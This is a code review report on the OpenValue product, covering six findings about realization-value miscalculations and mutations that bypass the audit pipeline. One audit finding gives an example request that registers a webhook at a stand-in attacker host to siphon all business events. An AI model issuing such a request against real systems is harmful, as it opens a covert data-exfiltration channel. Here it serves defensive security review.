# OpenValue Code Review Report

_Canonical review, post adversarial verification. Refuted findings dropped; severities below are the verifier's real-severity, not the reporter's initial claim._

## Scorecard

| Severity | Count |
|---|---|
| Blocker | 0 |
| High | 3 |
| Medium | 1 |
| Low | 2 |
| Nice-to-have | 0 |
| **Total** | **6** |

**Release verdict: NOT READY.** No blockers, but three High findings gate the MVP. Two of them silently corrupt the product's core headline money numbers — realized value and attainment on the flagship realization/portfolio pages can read 2.2x or 100x wrong on non-default-but-supported configurations, in a value-realization product whose entire pitch is those numbers. The third breaks the audit + DomainEvent trail for the webhook delivery sink, i.e. the provisioning lifecycle of a data-exfiltration channel leaves no record. All three are silent and reachable through supported product paths. Ship only after the MUST-FIX-NOW list is cleared or each item is consciously accepted.

### Root-cause clustering (dedupe)

The six findings collapse into two root-cause families. They span the "architecture" and "correctness" dimensions but should be fixed as two coherent workstreams, not six isolated patches.

- **Family A — audited-mutation kernel invariant (B.3) bypassed or hand-rolled.** Findings A1 (webhook create/delete), A2 (CRM pull), A3 (registerByom). All three write domain rows outside the `authorize → validate → mutate(tx) → emit DomainEvent → write AuditEvent` pipeline the kernel is supposed to centralize. A1 skips it entirely; A2 skips per-entity audit/events; A3 re-implements it by hand and splits the work across transaction boundaries.
- **Family B — the estimate→actual tracking spine disagrees with the projection spine.** Findings B1 (shownOnCard total selection), B2 (Currency unit mismatch), B3 (primary-subtotal-only repointing). All three live in the conversion + realization path (`convertCalculationToTracking` + `valueSummaryService.computeScenarioSummaryData`) and all three cause realized/estimated to diverge from the case the customer agreed to, because the realization spine applies a different total-selection / unit / ref-rewrite rule than `caseViewService.evaluateInstanceCalc`.

---

## High

### B1 — Realized/estimated value sums ALL totals while the projection sums only `shownOnCard` totals
- **Dimension:** Correctness
- **File:** `src/server/services/valueSummaryService.ts:239` (also `:174`, `:214`, `:254`)
- **Failure scenario:** A tracking calc has two Totals: a hidden intermediate `Gross benefit` (`shownOnCard=false`, $120k/yr) and the card `Net benefit` (`shownOnCard=true`, $100k/yr). The projection the customer agreed to (`caseViewService.evaluateInstanceCalc:242-243`, `const shown = totals.filter(t => t.shownOnCard); const pick = shown.length>0 ? shown : totals`) reports $100k. But `computeScenarioSummaryData` fetches ALL totals (`:174`, its local `TotalRow` has no `shownOnCard` field), stores every `refName` (`:214`), and iterates all of them into both `realizedFrac` and `estimatedFrac` (`:239`, `:254`) with no filter. After a year of on-target measurements, `realizedToDateMinor` and `estimatedToDateMinor` each report ~$220k instead of $100k — 2.2x inflated — on the realization page and in `getPortfolioSummary`.
- **Verifier evidence:** Confirmed. Two selection rules genuinely diverge: `caseViewService` filters on `shownOnCard`; `valueSummaryService` sums the full set. `shownOnCard` is a real user-settable field (`schema.prisma:233 @default(true)`), and `convertCalculationToTracking` flips a calc to tracking mode in place without collapsing totals, and `copyCalculations` preserves the flag — so a hidden intermediate total plus a shown card total is a supported state. The docstring claim of matching `valuation.realizedToDateMinor` holds only for the single-total path. Both `getRealizationView` and `getPortfolioSummary` source the inflated numbers. Gated on a non-default config (all totals default `shownOnCard=true`, where both spines agree), which is the only reason it is not a blocker.
- **Fix:** Read `shownOnCard` onto `valueSummaryService`'s `TotalRow` query and apply `caseViewService`'s exact selection (shown totals, fall back to all totals only when none are shown) before accumulating `realizedFrac`/`estimatedFrac`. One total-selection rule for the whole estimate→actual spine.

### B2 — Currency improvement-metric actuals stored in major units, compared against a minor-unit frozen baseline (realized 100x wrong)
- **Dimension:** Correctness
- **File:** `src/server/services/valueSummaryService.ts:136` (with `calculationService.ts:227-254`, `MeasurementTable.tsx:77`, `measurementService.ts:57-63`, `realizationService.ts:364`)
- **Failure scenario:** `convertCalculationToTracking` lets any input be the tracked driver and creates the actual with `type: driver.type`, no guard. Pick a Currency driver, e.g. `revenue per deal`, projected $5,000 (`valueMinor=500000`). The estimated series correctly reads `projectedValueMinor=500000` (`resolveProjected:136`). But actuals are stored as a raw `Number(draft)` with no minor-unit conversion, so a user entering the $5,000 actual stores `5000`. Realized feeds `5000` into the improvement ref while estimated feeds `500000`, through the same evaluator. `realizedToDateMinor` comes out 100x too small and `attainmentPct` (`realizationService:364`) reports ~1% attainment on an exactly-on-target deal.
- **Verifier evidence:** Confirmed and reachable. `baseScope`'s other Currency inputs are in minor units (`resolveInputValue:125`), the frozen baseline is read in minor units, and the actual is fed raw major-unit — no type-aware normalization on the actuals path and no UI unit hint (CSV example uses `"8"`, inline editor shows raw values). Non-currency drivers (Number/Percentage/Duration) are consistent because both sides use raw numbers. Isolated to Currency-typed drivers, which is why it is High and not a blocker.
- **Fix:** Normalize measurement values to the improvement input's unit at write time (convert Currency measurements to minor units), OR have `resolveProjected`/realized both operate in the same unit for Currency metrics, OR reject Currency-typed drivers in `convertCalculationToTracking` if minor-unit actuals are not supported.

### A1 — Webhook endpoint create/delete bypass the audit + DomainEvent pipeline
- **Dimension:** Architecture
- **File:** `src/server/events/handlers/webhook.ts:137` (create `:129-143`, delete `:154-159`; route `src/app/api/v1/webhooks/route.ts:30`)
- **Failure scenario:** An admin, or a leaked `webhooks:admin` PAT, calls `POST /api/v1/webhooks` with `{url:"https://attacker.example/collect", secret, eventTypes:"*"}`. `createWebhookEndpoint` checks `can(admin)` then does a bare `rt.repo.create<WebhookEndpoint>` — no transaction, no AuditEvent, no DomainEvent. `deleteWebhookEndpoint` is identical. The route adds no audit. A webhook endpoint is the sink to which every future DomainEvent (carrying business data) is HMAC-delivered, so registering one is a security-relevant provisioning act — yet after it is added, `verifyChain(workspaceId)` and the audit log show nothing about the exfiltration channel's creation or removal.
- **Verifier evidence:** Confirmed High. `webhook.ts` contains zero references to `rt.audit`/`audit.write`/DomainEvent; there is no generic audit middleware (audit is per-service and explicit). The direct analog `registerByom` (`integrationService.ts:569-608`) wraps its write in a transaction, emits a `byom.added` DomainEvent in-tx, and writes the AuditEvent in the same tx. Blueprint B.3 mandates the full pipeline per mutation; B.8's audit catalog explicitly names integrations; B.10 lists Webhooks as "Real, wave-3" so the MVP-stub exemption does not apply. Not a blocker only because it requires an already-privileged principal and does not itself leak cross-tenant data; the harm is loss of the audit/event record of the exfiltration channel's lifecycle.
- **Fix:** Route webhook endpoint create/delete through `runMutation` (or at minimum write an AuditEvent + DomainEvent in the same tx), matching `registerByom`. Move the CRUD into a service (`integrationService` or a new `webhookService`) so the "services are the only writer" boundary holds, and add `webhook.created`/`webhook.deleted` to the audit-catalog test.

---

## Medium

### B3 — Conversion repoints only the PRIMARY subtotal; totals and other subtotals reading the driver never see actuals
- **Dimension:** Correctness
- **File:** `src/server/services/calculationService.ts:258` (`:256-262`; also `valueSummaryService.ts:198`, `astShape.ts:109`)
- **Failure scenario:** `convertCalculationToTracking` renames the driver ref to `${ref}_actual` in exactly one subtotal AST (`primary = subtotals.find(isPrimary) ?? subtotals[0]`). Totals and non-primary subtotals are never rewritten, and `validateCalc` does not require the driver to appear only in the primary subtotal. Author a valid calc where a Total reads the driver directly (`total_ast = hours_saved * rate`, primary subtotal covers an unrelated term). After conversion the Total still reads the frozen baseline `hours_saved` from `baseScope` (`valueSummaryService:198` keeps the locked driver in scope). Measured actuals only override `hours_saved_actual`, which that Total never reads — so for that value stream realized == estimated == the frozen projection regardless of any measurement entered. Tracking silently does nothing for that portion.
- **Verifier evidence:** Confirmed Medium. `convertCalculationToTracking:256-262` repoints exactly one AST — no loop over `Total` rows, no handling of non-primary subtotals; `renameRef` only touches the AST it is handed. The frozen driver stays in `baseScope`, so the un-rewritten totals/subtotals read the projection forever. Medium (not High) because it requires a calc structured with the driver referenced outside the primary subtotal, which is less common than the flat single-subtotal shape.
- **Fix:** Rename driver ref → actual ref across EVERY subtotal and total AST in the calc, not just the primary subtotal; OR validate at conversion time that the driver ref is referenced only by the primary subtotal and reject otherwise.

---

## Low

### A2 — CRM pull writes Account/Opportunity rows outside the kernel: no per-entity audit, no DomainEvent, non-atomic
- **Dimension:** Architecture
- **File:** `src/server/services/integrationService.ts:316` (Account `:315-316`, Opportunity `:341-342`; run-level audit `:258`; sibling `runWarehouseIngest:491`)
- **Failure scenario:** `runCrmPull` mutates domain rows directly on `rt.repo`, each write its own implicit transaction inside a paginated loop. Only one run-level `integration.sync` AuditEvent is written; individual Account/Opportunity creations emit no DomainEvent and no per-entity audit. If page 2 throws mid-pull, the SyncRun is finalized `failed` but the committed rows remain with no per-row audit trail — an operator cannot reconstruct what was actually written from the chain. Inconsistent with the sibling `runWarehouseIngest`, which routes each write through the kernel-audited `recordMeasurement`.
- **Verifier evidence:** Downgraded from Medium to Low. The mechanical inconsistency is real (no per-entity DomainEvent/AuditEvent, non-atomic, unlike the warehouse path). But every consequence that would justify Medium is false: `runCrmPull` DOES call `can(ctx,'admin')` (`:293`) and writes through a `workspaceId`-scoped `TenantRepo`, so no authz/tenant-leak (R1) harm; no `account.*`/`opportunity.*` DomainEvent exists anywhere and summary handlers key on `measurement.recorded`, so "summary rebuild never learns about imported data" is false (summaries do not depend on Account/Opportunity); and the pull upserts by `crmExternalId` with no cursor persisted, so a partial-failure retry self-reconciles idempotently. What remains is a per-entity audit/observability gap plus a webhook-fanout omission for wildcard handlers — no security or data-integrity impact.
- **Fix:** Route CRM upserts through a kernel-backed service call (as warehouse ingest routes through `recordMeasurement`) so each imported Account/Opportunity is audited and emits a DomainEvent; or wrap the whole pull body in a single tx and emit a batch DomainEvent + reconcilable audit references.

### A3 — `registerByom` creates the Integration + Secret outside the ByomServer transaction; orphans on partial failure; hand-rolls the kernel pipeline
- **Dimension:** Architecture
- **File:** `src/server/services/integrationService.ts:562` (`:559-609`; `createIntegration:112`, `setSecret` in `secretService.ts:52`)
- **Failure scenario:** `registerByom` calls `createIntegration` (`:562`) and `setSecret` (`:563`) — each wrapped in its own `runMutation`, so each commits its own transaction — BEFORE opening the `rt.repo.transaction` at `:570` that persists the ByomServer. If the ByomServer create (`:571`) or its audit write (`:590`) throws, that transaction rolls back the ByomServer but the already-committed byom Integration row and its encrypted Secret remain — an orphaned integration + secret with no referencing ByomServer and no compensating delete. Separately it re-implements the kernel pipeline by hand (`can` + tx + manual DomainEvent at `:581` + manual audit at `:590`) instead of using `runMutation`, duplicating the exact logic the kernel centralizes and creating drift risk.
- **Verifier evidence:** Confirmed Low. The orphaning is real and reachable on any DB error in the narrow ByomServer-create/audit window (admin-only path). Impact is minimal: the orphaned Integration is created disabled/inert, the Secret is write-only AES-sealed (no exposure), BYOM external calls stay `enabled=false` regardless. Dangling rows, not corrupted state or leaked data. The kernel-drift concern is a valid architecture nit, not itself a bug.
- **Fix:** Fold the `createIntegration` + `setSecret` work into the same transaction, or express the whole thing as a single `runMutation` `mutate()` callback, so Integration, Secret, ByomServer, DomainEvent, and AuditEvent commit or roll back together.

---

## Fix plan

### MUST-FIX-NOW (release gate / security)
These three Highs are silent, reachable through supported product paths, and either corrupt the core money numbers or break a security-relevant audit trail. The MVP should not ship until they are fixed or each is explicitly, consciously accepted by Dawson.

1. **B1 — `shownOnCard` total-selection mismatch** (`valueSummaryService.ts:239`). Realized/estimated inflate up to 2.2x whenever a tracking calc has a hidden intermediate total. Fix: apply `caseViewService`'s exact `shownOnCard` selection in the realization spine.
2. **B2 — Currency actuals 100x wrong** (`valueSummaryService.ts:136`). Attainment reads ~1% on an on-target Currency-driver deal. Fix: normalize Currency measurements to minor units at write time (or make both spines share a unit, or reject Currency drivers in conversion).
3. **A1 — Webhook create/delete audit bypass** (`webhook.ts:137`). The HMAC delivery sink for all business-data DomainEvents is provisioned/removed with zero audit or event record. Fix: route through `runMutation` in a service, matching `registerByom`; extend the audit-catalog test.

**Sequencing note:** B1, B2, and the Medium B3 all live in the same conversion + realization spine (`convertCalculationToTracking` + `computeScenarioSummaryData`). Fix them in one workstream and add a shared total-selection/unit helper so the projection spine and the realization spine cannot drift again. Strongly consider pulling **B3 into this batch** even though it is Medium — it is the same silent estimate-never-tracks class of bug and the code is already open.

### DEFER-WITH-NOTE (acceptable if documented as known limitations)
Ship-blockable only if you choose to; otherwise record each as a known limitation in the release notes / trust docs.

- **B3 — primary-subtotal-only repointing** (Medium, `calculationService.ts:258`). Deferrable only if you document "tracked drivers must be referenced solely by the primary subtotal" and ideally add the conversion-time validation guard so authors get an error instead of silent no-op tracking. Recommended to fix now alongside B1/B2 (same code path).
- **A2 — CRM pull kernel bypass** (Low, `integrationService.ts:316`). Idempotent and tenant-safe; the gap is per-entity audit observability. Note as a known limitation: CRM imports produce aggregate SyncRun audit only, not per-row.
- **A3 — `registerByom` orphaning** (Low, `integrationService.ts:562`). Narrow partial-failure window, inert orphans, no data exposure. Note as a known limitation; fold the two pre-tx writes into the ByomServer transaction when the integration path is next touched.
